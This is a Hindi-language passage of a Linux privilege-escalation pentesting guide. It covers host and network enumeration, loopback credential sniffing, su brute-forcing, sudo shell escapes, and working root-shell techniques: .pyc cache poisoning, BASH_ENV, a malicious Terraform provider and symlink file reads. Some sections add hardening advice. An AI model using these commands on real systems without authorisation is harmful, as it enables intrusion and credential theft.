## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**RunC** के ज़रिए विशेषाधिकार बढ़ाना

यदि आपको पता चलता है कि आप **`runc`** कमांड का उपयोग कर सकते हैं, तो निम्न पृष्ठ पढ़ें, क्योंकि **आप विशेषाधिकार बढ़ाने के लिए इसका दुरुपयोग कर सकते हैं**]:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus एक परिष्कृत **अंतर-प्रक्रिया संचार (IPC) प्रणाली** है, जो अनुप्रयोगों को कुशलतापूर्वक परस्पर संवाद करने और डेटा साझा करने में सक्षम बनाती है। आधुनिक Linux प्रणाली को ध्यान में रखकर बनाई गई यह प्रणाली, विभिन्न प्रकार के अनुप्रयोग संचार के लिए एक सुदृढ़ ढाँचा प्रदान करती है।<sup>[[16]](#references)</sup>

यह प्रणाली बहुमुखी है और बुनियादी IPC को समर्थन देती है, जो प्रक्रियाओं के बीच डेटा आदान-प्रदान को बेहतर बनाता है और **उन्नत UNIX डोमेन सॉकेट** जैसा है। इसके अलावा, यह घटनाओं या संकेतों को प्रसारित करने में मदद करती है, जिससे सिस्टम के घटकों के बीच निर्बाध एकीकरण को बढ़ावा मिलता है। उदाहरण के लिए, आने वाली कॉल के बारे में Bluetooth डेमॉन का संकेत म्यूज़िक प्लेयर को आवाज़ बंद करने के लिए प्रेरित कर सकता है, जिससे उपयोगकर्ता का अनुभव बेहतर होता है। इसके अतिरिक्त, D-Bus एक रिमोट ऑब्जेक्ट सिस्टम का समर्थन करती है, जो अनुप्रयोगों के बीच सेवा अनुरोधों और मेथड इनवोकेशन को सरल बनाती है और उन प्रक्रियाओं को सुव्यवस्थित करती है जो परंपरागत रूप से जटिल थीं।

D-Bus **अनुमति/अस्वीकृति मॉडल** पर काम करती है और मेल खाने वाले नीति नियमों के संचयी प्रभाव के आधार पर संदेश अनुमतियों (मेथड कॉल, सिग्नल उत्सर्जन आदि) का प्रबंधन करती है। ये नीतियाँ बस के साथ होने वाली अंतःक्रियाओं को निर्दिष्ट करती हैं और इन अनुमतियों का दुरुपयोग करके विशेषाधिकार बढ़ाने की संभावना पैदा कर सकती हैं।

`/etc/dbus-1/system.d/wpa_supplicant.conf` में ऐसी नीति का एक उदाहरण दिया गया है, जिसमें रूट उपयोगकर्ता को `fi.w1.wpa_supplicant1` का स्वामी बनने, उसे संदेश भेजने और उससे संदेश प्राप्त करने की अनुमतियाँ दी गई हैं।

किसी निर्दिष्ट उपयोगकर्ता या समूह के बिना बनाई गई नीतियाँ सभी पर लागू होती हैं, जबकि "default" संदर्भ की नीतियाँ उन सभी पर लागू होती हैं जो अन्य विशिष्ट नीतियों के दायरे में नहीं आते।

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**यहाँ जानें कि D-Bus संचार की गणना और उसका शोषण कैसे करें:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**नेटवर्क**

नेटवर्क की गणना करना और मशीन की स्थिति का पता लगाना हमेशा दिलचस्प होता है।

### <span class="translation-source-anchor" id="generic-enumeration"></span>सामान्य गणना

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

यदि `/etc/inetd.conf` की कोई सक्रिय प्रविष्टि GNU Inetutils के `telnetd` को रूट के रूप में चलाती है, तो कॉन्फ़िगर किए गए बाइनरी का संस्करण और स्थानीय लिस्नर जाँचें, भले ही पोर्ट केवल लूपबैक से जुड़ा हो। GNU Inetutils 1.9.3 से 2.7 तक के संस्करणों में [Telnet प्रमाणीकरण को बायपास करने की एक खामी](https://seclists.org/oss-sec/2026/q1/89) थी, जिसमें क्लाइंट द्वारा दिया गया `USER`, `login -f` तक पहुँचता था (CVE-2026-24061)। कोई प्रक्रिया या संस्करण स्ट्रिंग केवल एक संकेत है; इसे उजागर मानने से पहले विक्रेता के पैच की स्थिति और वास्तविक डेमॉन की पुष्टि करें। [Telnet मार्गदर्शिका](../../../network-services-pentesting/pentesting-telnet.md) में अधिक जानकारी है।

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>बाहरी ट्रैफ़िक फ़िल्टरिंग की त्वरित प्रारंभिक जाँच

यदि होस्ट कमांड चला सकता है, लेकिन कॉलबैक विफल होते हैं, तो DNS, ट्रांसपोर्ट, प्रॉक्सी और रूट फ़िल्टरिंग की जल्दी से अलग-अलग जाँच करें:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>खुले पोर्ट

मशीन तक पहुँचने से पहले, हमेशा उन नेटवर्क सेवाओं की जाँच करें जिनसे आप पहले संवाद नहीं कर पाए थे:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

लिस्नरों को उनके बाइंड लक्ष्य के आधार पर वर्गीकृत करें:

- `0.0.0.0` / `[::]`: सभी स्थानीय इंटरफ़ेस पर उजागर।
- `127.0.0.1` / `::1`: केवल स्थानीय (टनल/फ़ॉरवर्ड के लिए अच्छे उम्मीदवार)।
- विशिष्ट आंतरिक IP (जैसे `10.x`, `172.16/12`, `192.168.x`, `fe80::`): आम तौर पर केवल आंतरिक नेटवर्क सेगमेंट से ही पहुँच योग्य होते हैं।

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>केवल स्थानीय सेवाओं की जाँच का वर्कफ़्लो

जब आप किसी होस्ट पर नियंत्रण हासिल करते हैं, तो `127.0.0.1` से बँधी सेवाएँ अक्सर पहली बार आपके शेल से पहुँच योग्य हो जाती हैं। एक त्वरित स्थानीय वर्कफ़्लो यह है:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>नेटवर्क स्कैनर के रूप में LinPEAS (केवल नेटवर्क मोड)

स्थानीय PE जाँचों के अलावा, linPEAS एक केंद्रित नेटवर्क स्कैनर के रूप में चल सकता है। यह `$PATH` में उपलब्ध बाइनरी का उपयोग करता है (आमतौर पर `fping`, `ping`, `nc`, `ncat`) और कोई टूल इंस्टॉल नहीं करता।

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

अगर आप `-d`, `-p`, या `-i` को `-t` के बिना देते हैं, तो linPEAS एक शुद्ध नेटवर्क स्कैनर की तरह काम करता है (विशेषाधिकार-वृद्धि की बाकी जाँचें छोड़कर)।

### <span class="translation-source-anchor" id="sniffing"></span>ट्रैफ़िक सूँघना

जाँचें कि क्या आप ट्रैफ़िक सूँघ सकते हैं। अगर ऐसा कर सकते हैं, तो संभव है कि आप कुछ क्रेडेंशियल हासिल कर लें।

```
timeout 1 tcpdump
```

त्वरित व्यावहारिक जाँचें:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

लूपबैक (`lo`) पोस्ट-एक्सप्लॉइटेशन में विशेष रूप से उपयोगी है, क्योंकि कई केवल-आंतरिक सेवाएँ वहाँ टोकन/कुकीज़/क्रेडेंशियल उजागर करती हैं:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

अभी कैप्चर करें, बाद में पार्स करें:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>उपयोगकर्ता

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>सामान्य एन्यूमरेशन

जाँचें कि आप **कौन** हैं, आपके पास कौन-से **विशेषाधिकार** हैं, सिस्टम में कौन-से **उपयोगकर्ता** हैं, कौन **लॉगिन** कर सकता है और किनके पास **रूट विशेषाधिकार हैं:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>बड़ा UID

Linux के कुछ संस्करण एक बग से प्रभावित थे, जो **UID > INT_MAX** वाले उपयोगकर्ताओं को विशेषाधिकार बढ़ाने की अनुमति देता है। अधिक जानकारी: [यहाँ](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [यहाँ](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) और [यहाँ](https://twitter.com/paragonsec/status/1071152249529884674)।<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
इसे **एक्सप्लॉइट करें** , इसका उपयोग करके: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>समूह

जाँचें कि क्या आप **किसी ऐसे समूह के सदस्य** हैं जो आपको रूट विशेषाधिकार दे सकता है:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>क्लिपबोर्ड

जाँचें कि क्या क्लिपबोर्ड के अंदर कोई दिलचस्प चीज़ मौजूद है (यदि संभव हो)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>पासवर्ड नीति

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>ज्ञात पासवर्ड

अगर आपको परिवेश का कोई **पासवर्ड पता है** , तो उस पासवर्ड का उपयोग करके **हर उपयोगकर्ता के रूप में लॉग इन करने की कोशिश करें**।

### <span class="translation-source-anchor" id="su-brute"></span>Su ब्रूट

अगर आपको बहुत शोर मचाने की परवाह नहीं है और कंप्यूटर पर `su` तथा `timeout` बाइनरी मौजूद हैं, तो आप [su-bruteforce](https://github.com/carlospolop/su-bruteforce) का उपयोग करके उपयोगकर्ताओं पर ब्रूट-फ़ोर्स आज़मा सकते हैं।\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) `-a` पैरामीटर के साथ उपयोगकर्ताओं पर ब्रूट-फ़ोर्स करने की कोशिश भी करता है।

## <span class="translation-source-anchor" id="writable-path-abuses"></span>लिखने योग्य PATH का दुरुपयोग

### <span class="translation-source-anchor" id="path-1"></span>$PATH

अगर आपको पता चलता है कि आप $PATH के किसी फ़ोल्डर में **लिख सकते हैं** , तो उस लिखने योग्य फ़ोल्डर में **बैकडोर बनाकर** विशेषाधिकार बढ़ा सकते हैं। बैकडोर का नाम ऐसे किसी कमांड का होना चाहिए जिसे कोई दूसरा उपयोगकर्ता (आदर्श रूप से root) चलाने वाला हो और जो $PATH में आपके लिखने योग्य फ़ोल्डर से पहले मौजूद किसी फ़ोल्डर से लोड **न हो**।

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO और SUID

आपको sudo का उपयोग करके कुछ कमांड चलाने की अनुमति हो सकती है, या उन पर suid बिट सेट हो सकती है। इसे इस तरह जाँचें:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

कुछ **अनपेक्षित कमांड आपको फ़ाइलें पढ़ने और/या लिखने, यहाँ तक कि कमांड चलाने की अनुमति देते हैं**।<sup>[[8]](#references)</sup> उदाहरण के लिए:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Sudo कॉन्फ़िगरेशन किसी उपयोगकर्ता को पासवर्ड जाने बिना दूसरे उपयोगकर्ता के विशेषाधिकारों से कुछ कमांड चलाने की अनुमति दे सकता है।

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

इस उदाहरण में, उपयोगकर्ता `demo` `vim` को `root` के रूप में चला सकता है। अब root डायरेक्टरी में SSH कुंजी जोड़कर या `sh` चलाकर शेल प्राप्त करना आसान है।

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>sudo स्क्रिप्ट में बिना उद्धरण वाला Bash तुलना-चेक

Bash में, `[[ "$protected" == $candidate ]]` का दायाँ पक्ष एक पैटर्न होता है। अगर root विशेषाधिकारों से चल सकने वाली sudo स्क्रिप्ट `candidate` को कॉल करने वाले के नियंत्रण वाली फ़ाइल से भरती है, तो `prefix*` जैसा मान किसी संरक्षित स्ट्रिंग की शुरुआत से मेल खा सकता है। इसके बाद, सफलता और त्रुटि के अलग-अलग रास्ते प्रीफ़िक्स ओरेकल उजागर कर सकते हैं। जब शाब्दिक समानता चाहिए, तो दाएँ पक्ष को उद्धरणों में रखें (`[[ "$protected" == "$candidate" ]]`)। बिना उद्धरण वाली तुलना को शोषण योग्य मानने से पहले, sudo के वास्तविक आर्ग्युमेंट, इनपुट का स्रोत और शाखाओं के दिखाई देने वाले व्यवहार की जाँच करें। [GNU Bash मैनुअल](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) इस पैटर्न के व्यवहार को परिभाषित करता है।

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>sudo के अंतर्गत PrusaSlicer प्रोजेक्ट फ़ाइलें

यदि `prusaslicer` या `prusa-slicer` के लिए बिना किसी प्रतिबंध वाला, रूट-सक्षम sudo अनुदान दिया गया है और कॉल करने वाला यह चुन सकता है कि कौन-सा `.3mf` प्रोजेक्ट स्लाइस किया जाए, तो इसकी समीक्षा करना उचित है। किसी प्रोजेक्ट में पोस्ट-प्रोसेसिंग स्क्रिप्ट हो सकती है, जो G-code निर्यात किए जाने पर चलती है; विशेष रूप से तैयार किए गए प्रोजेक्ट PrusaSlicer के 2.6.1 तक के संस्करणों में कमांड चला सकते थे ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268))। यह निष्कर्ष निकालने से पहले कि विशेषाधिकार सीमा तक पहुँचना संभव है, प्रभावी sudo नियम, बाइनरी संस्करण और विक्रेता के पैच, प्रोजेक्ट का स्रोत तथा यह पुष्टि करें कि संबंधित निर्यात पथ चलता है या नहीं। एक निश्चित प्रोजेक्ट आर्ग्युमेंट या प्रभावी `NOEXEC` नीति नतीजे को बदल सकती है। सिर्फ़ स्लाइसर इंस्टॉल होना, विशेषाधिकार-वृद्धि का रास्ता साबित नहीं करता।

### SETENV

यह निर्देश उपयोगकर्ता को कुछ चलाते समय **एनवायरनमेंट वेरिएबल सेट करने** की अनुमति देता है:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

**HTB मशीन Admirer पर आधारित** यह उदाहरण, स्क्रिप्ट को रूट के रूप में चलाते समय मनमानी Python लाइब्रेरी लोड करने के लिए **PYTHONPATH हाइजैकिंग** के प्रति **असुरक्षित** था:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>sudo-अनुमत Python इम्पोर्ट में लिखने योग्य `__pycache__` / `.pyc` को दूषित करना

यदि **sudo-अनुमत Python स्क्रिप्ट** ऐसे मॉड्यूल को इम्पोर्ट करती है, जिसकी पैकेज डायरेक्टरी में **लिखने योग्य `__pycache__`** है, तो आप कैश की गई `.pyc` फ़ाइल बदलकर अगले इम्पोर्ट पर विशेषाधिकार-प्राप्त उपयोगकर्ता के रूप में कोड चला सकते हैं।<sup>[[30]](#references)</sup>

- यह क्यों काम करता है:
  - CPython बाइटकोड कैश को `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup> में रखता है।
  - इंटरप्रेटर **हेडर** (मैजिक वैल्यू और स्रोत से जुड़े टाइमस्टैम्प/हैश मेटाडेटा) की पुष्टि करता है, फिर उसके बाद रखे गए मार्शल किए हुए कोड ऑब्जेक्ट को चलाता है।
  - यदि डायरेक्टरी लिखने योग्य है, इसलिए आप कैश की गई फ़ाइल को **मिटाकर फिर से बना** सकते हैं, तो रूट के स्वामित्व वाली लेकिन लिखने योग्य नहीं `.pyc` फ़ाइल को फिर भी बदला जा सकता है।
- आम स्थिति:
  - `sudo -l` में ऐसी Python स्क्रिप्ट या रैपर दिखता है जिसे आप रूट के रूप में चला सकते हैं।
  - वह स्क्रिप्ट `/opt/app/`, `/usr/local/lib/...` आदि से कोई स्थानीय मॉड्यूल इम्पोर्ट करती है।
  - इम्पोर्ट किए गए मॉड्यूल की `__pycache__` डायरेक्टरी आपके उपयोगकर्ता या सभी के लिए लिखने योग्य है।

त्वरित जाँच:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

यदि आप विशेषाधिकार-प्राप्त स्क्रिप्ट की जाँच कर सकते हैं, तो इम्पोर्ट किए गए मॉड्यूल और उनका कैश पथ पहचानें:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

दुरुपयोग की प्रक्रिया:

1. यदि वैध कैश फ़ाइल पहले से मौजूद न हो, तो उसे बनवाने के लिए sudo-अनुमत स्क्रिप्ट एक बार चलाएँ।
2. वैध `.pyc` फ़ाइल के पहले 16 बाइट पढ़ें और उन्हें दूषित फ़ाइल में दोबारा इस्तेमाल करें।
3. एक पेलोड कोड ऑब्जेक्ट संकलित करें, उसे `marshal.dumps(...)` करें, मूल कैश फ़ाइल मिटाएँ और मूल हेडर के साथ अपना दुर्भावनापूर्ण बाइटकोड जोड़कर उसे फिर से बनाएँ।
4. स्क्रिप्ट को sudo की अनुमति के साथ फिर से चलाएँ, ताकि इम्पोर्ट आपका पेलोड रूट के रूप में चलाए।

महत्वपूर्ण टिप्पणियाँ:

- मूल हेडर का पुनः उपयोग करना महत्वपूर्ण है, क्योंकि Python कैश मेटाडेटा की जाँच स्रोत फ़ाइल से करता है, न कि इस बात की कि बाइटकोड का मुख्य भाग वास्तव में स्रोत से मेल खाता है या नहीं।
- यह विशेष रूप से तब उपयोगी है, जब स्रोत फ़ाइल का स्वामी रूट हो और उसमें लिखना संभव न हो, लेकिन उसे रखने वाली `__pycache__` डायरेक्टरी में लिखा जा सकता हो।
- `PYTHONDONTWRITEBYTECODE=1` और `python -B` Python को नई `.pyc` फ़ाइलें लिखने से रोकते हैं; वे पहले से मौजूद, हमलावर द्वारा बदले गए वैध कैश को लोड करने से उसे **नहीं** रोकते। महत्वपूर्ण सीमा यह है कि क्या कम विशेषाधिकार वाला उपयोगकर्ता ऐसे कैश को बदल सकता है, जिसे विशेषाधिकार प्राप्त इम्पोर्ट स्वीकार करेगा। Python कैश किए गए बाइटकोड को लोड करने से पहले टाइमस्टैम्प/आकार या हैश मेटाडेटा की जाँच करता है। [Python इम्पोर्ट संदर्भ](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) और [कमांड-लाइन दस्तावेज़](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE) देखें।

न्यूनतम प्रूफ़-ऑफ़-कॉन्सेप्ट का रूप:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- सुनिश्चित करें कि विशेषाधिकार प्राप्त Python इम्पोर्ट पथ की कोई भी डायरेक्टरी कम विशेषाधिकार वाले उपयोगकर्ताओं द्वारा लिखने योग्य न हो—इसमें `__pycache__` भी शामिल है।
- कैश डायरेक्टरी के स्वामित्व और अनुमतियों का ऑडिट करें, इसमें मौजूदा `.pyc` फ़ाइलें भी शामिल हैं। बाइटकोड लेखन अक्षम करने से नए कैश बनने की संभावना घट सकती है, लेकिन इससे ऐसे मौजूदा कैश निष्प्रभावी नहीं होते जिन्हें बदला जा सकता है।
- लिखने योग्य स्थानीय Python मॉड्यूल और कैश डायरेक्टरी को उसी तरह मानें, जैसे आप रूट द्वारा चलाए जाने वाले लिखने योग्य शेल स्क्रिप्ट या साझा लाइब्रेरी को मानेंगे।

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>sudo env_keep के ज़रिए संरक्षित BASH_ENV → रूट शेल

यदि sudoers `BASH_ENV` को संरक्षित रखता है (जैसे, `Defaults env_keep+="ENV BASH_ENV"`), तो किसी अनुमत कमांड को चलाते समय रूट के रूप में मनमाना कोड चलाने के लिए Bash के नॉन-इंटरैक्टिव स्टार्टअप व्यवहार का लाभ उठाया जा सकता है।<sup>[[24]](#references)</sup>

- यह क्यों काम करता है: नॉन-इंटरैक्टिव शेल के लिए, Bash लक्ष्य स्क्रिप्ट चलाने से पहले `$BASH_ENV` का मूल्यांकन करता है और उस फ़ाइल को स्रोत करता है। sudo के कई नियम किसी स्क्रिप्ट या शेल रैपर को चलाने की अनुमति देते हैं। यदि sudo द्वारा `BASH_ENV` संरक्षित है, तो आपकी फ़ाइल रूट विशेषाधिकारों के साथ स्रोत की जाती है।<sup>[[23]](#references)</sup>

- Requirements:
  - ऐसा sudo नियम जिसे आप चला सकते हैं (कोई भी लक्ष्य जो `/bin/bash` को नॉन-इंटरैक्टिव रूप से चलाता हो, या कोई भी bash स्क्रिप्ट)।
  - `BASH_ENV`, `env_keep` में मौजूद हो (`sudo -l` से जाँचें)।

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - `env_keep` से `BASH_ENV` (और `ENV`) हटाएँ; `env_reset` को प्राथमिकता दें।
  - sudo-अनुमत कमांड के लिए शेल रैपर से बचें; न्यूनतम बाइनरी का उपयोग करें।
  - संरक्षित एनवायरनमेंट वेरिएबल का उपयोग होने पर sudo I/O लॉगिंग और अलर्टिंग पर विचार करें।

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>संरक्षित HOME के साथ sudo के ज़रिए Terraform (!env_reset)

जब sudo किसी अधिक विशेषाधिकार वाले उपयोगकर्ता के रूप में Terraform चलाने की अनुमति देता है, तो `!env_reset` इस बात की जाँच करने का संकेत है कि उस विशिष्ट नियम में वास्तव में कौन-से एनवायरनमेंट वेरिएबल बने रहते हैं। कॉलर द्वारा लिखने योग्य `.terraformrc` या `terraform.rc` को सक्रिय CLI कॉन्फ़िगरेशन मानने से पहले प्रभावी `HOME` या `TF_CLI_CONFIG_FILE` की पुष्टि करें। `provider_installation.dev_overrides` प्रविष्टि तभी मायने रखती है, जब तय Terraform कमांड उस प्रोवाइडर को लोड करे और कॉलर चयनित डायरेक्टरी में उसका एक्ज़ीक्यूटेबल रख सके।<sup>[[25]](#references)</sup>

- आवश्यक प्रोवाइडर को किसी लिखने योग्य डायरेक्टरी पर इंगित करें और प्रोवाइडर के नाम पर एक दुर्भावनापूर्ण प्लगइन रखें (जैसे, `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform Go प्लगइन हैंडशेक में विफल हो जाएगा, लेकिन बंद होने से पहले पेलोड को root के रूप में निष्पादित करेगा और पीछे एक SUID शेल छोड़ देगा।

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VAR ओवरराइड + सिमलिंक सत्यापन को बायपास करना

अगर संबंधित sudo नियम उन्हें सुरक्षित रखता है, तो Terraform वैरिएबल `TF_VAR_<name>` एनवायरनमेंट वैरिएबल के ज़रिए दिए जा सकते हैं। सोर्स-सिमलिंक से **पढ़ने** के लिए ऐसे प्रोवाइडर की भी ज़रूरत है जो लिंक को फ़ॉलो करे और संरक्षित परिणाम को कॉलर द्वारा पढ़े जा सकने वाले गंतव्य पर कॉपी करे। डेस्टिनेशन-सिमलिंक से **लिखने** के लिए अलग से कॉलर के नियंत्रण वाली डेस्टिनेशन एंट्री और ऐसा विशेषाधिकार-प्राप्त प्रोवाइडर चाहिए जो लिखते समय उसे फ़ॉलो करे; बाद में चलने वाला शेड्यूल किया गया जॉब इसका केवल एक संभावित परिणाम है। इनमें से किसी भी तरीके को आज़माने से पहले, केवल-पढ़ने वाले कमांड जैसे `sudo -l`, `stat`, और `readlink` से सटीक sudo अनुमति, संबंधित `.tf` फ़ाइलें, चुना गया CLI कॉन्फ़िगरेशन और पाथ का स्वामित्व जाँचें। `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` जैसे कमज़ोर शाब्दिक सत्यापन सिमलिंक का समाधान नहीं करते:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

